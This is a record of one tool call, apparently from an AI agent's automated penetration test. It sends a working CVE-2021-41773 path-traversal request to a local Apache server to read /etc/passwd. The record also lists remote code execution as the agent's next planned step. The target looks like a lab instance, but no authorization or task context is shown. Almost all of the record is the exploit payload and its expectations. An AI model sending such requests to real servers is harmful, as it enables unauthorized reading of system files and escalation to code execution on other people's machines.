# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 期望200+passwd内容确认单重编码穿越有效或400/403/404确认无效","directly_call_identifier":"cve41773_passwd_read","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","keyword":"root:","method":"GET","packet":"GET /cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1\nHost: 127.0.0.1:32835\nUser-Agent: Mozilla/5.0\nAccept: */*\nConnection: close\n","redirect-times":0,"show-request":"yes","timeout":10},"next_movements":[{"id":"exploit_path_traversal_rce","op":"doing"}]}
```

